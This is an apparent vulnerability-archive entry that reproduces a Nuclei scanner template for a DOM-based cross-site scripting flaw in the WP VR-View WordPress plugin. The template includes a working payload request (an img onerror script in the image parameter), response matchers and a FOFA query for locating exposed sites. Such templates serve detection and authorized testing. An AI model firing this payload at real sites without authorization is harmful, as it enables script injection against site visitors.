---
title: 'wp-vr-view-xss: WP VR-View Plugin - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WP VR-View
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-vr-view-xss.yaml
biupoc_url: https://poc.biu.life/ti/DPjkaay4d5ub-0T743HW8MDKlnjE_bEdKdO3SrPN_0OKLpZ-qVS4TfS--Vjy8qWQkOodvgdCcD9AAFStSfT2MItCgukdpHAe28mrWDwp
references:
- https://wpscan.com/vulnerability/fdff61d9-f236-474f-ac3e-90def10c004b/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-vr-view-xss.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-vrview-cross-site-scripting-1-1-3/
- https://blog.mindedsecurity.com/2018/04/dom-based-cross-site-scripting-in.html
- https://seguridadwp.es/vulnerabilidades-wp/2018/04/wp-vr-view-xss-1-6-38142dc1
- https://patchstack.com/database/wordpress/plugin/wpvr/vulnerability/wordpress-wp-vr-plugin-8-5-42-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpvr/wp-vr-360-panorama-and-free-virtual-tour-builder-for-wordpress-8532-authenticated-contributor-stored-cross-site-scripting
---

# wp-vr-view-xss: WP VR-View Plugin - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DPjkaay4d5ub-0T743HW8MDKlnjE_bEdKdO3SrPN_0OKLpZ-qVS4TfS--Vjy8qWQkOodvgdCcD9AAFStSfT2MItCgukdpHAe28mrWDwp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WP VR-View
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

While testing the VRView web application, we discovered a DOM Based Cross-Site Scripting Vulnerability in the handling of errors through an inappropriate use of the "innerHTML" property. The use of this property must be combined with the encoding of the data before it is used for data assignment, and in this case, it wasn't used safely.

## PoC

```yaml
id: wp-vr-view-xss

info:
  name: WP VR-View Plugin - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    While testing the VRView web application, we discovered a DOM Based Cross-Site Scripting Vulnerability in the handling of errors through an inappropriate use of the "innerHTML" property. The use of this property must be combined with the encoding of the data before it is used for data assignment, and in this case, it wasn't used safely.
  reference:
    - https://blog.mindedsecurity.com/2018/04/dom-based-cross-site-scripting-in.html
  metadata:
    max-request: 2
    fofa-query: body="/wp-content/plugins/wp-vr-view/"
  tags: wp,wp-plugin,wordpress,wp-vr-view,xss,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body
        words:
          - '/wp-content/plugins/wp-vr-view'
        internal: true

  - raw:
      - |
        GET /wp-content/plugins/wp-vr-view/asset/?image=<img%20src=x%20onerror=alert(document.domain)> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<img src=x onerror=alert(document.domain)>'

      - type: word
        part: content_type
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100dd6e424606367248189efc350a8644e36570ec8d36229fc531c90c52ac19417d02207f7318e8c24761ea0d08d784de94258f8d677a8a533f2405985cff78fb4bfb03:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-vr-view-xss-wp-vr-view-plugin-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-vr-view-xss-wp-vr-view-plugin-cross-site-scripting.yaml)


## 参考链接

- https://wpscan.com/vulnerability/fdff61d9-f236-474f-ac3e-90def10c004b/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-vr-view-xss.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-vrview-cross-site-scripting-1-1-3/
- https://blog.mindedsecurity.com/2018/04/dom-based-cross-site-scripting-in.html
- https://seguridadwp.es/vulnerabilidades-wp/2018/04/wp-vr-view-xss-1-6-38142dc1
- https://patchstack.com/database/wordpress/plugin/wpvr/vulnerability/wordpress-wp-vr-plugin-8-5-42-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpvr/wp-vr-360-panorama-and-free-virtual-tour-builder-for-wordpress-8532-authenticated-contributor-stored-cross-site-scripting
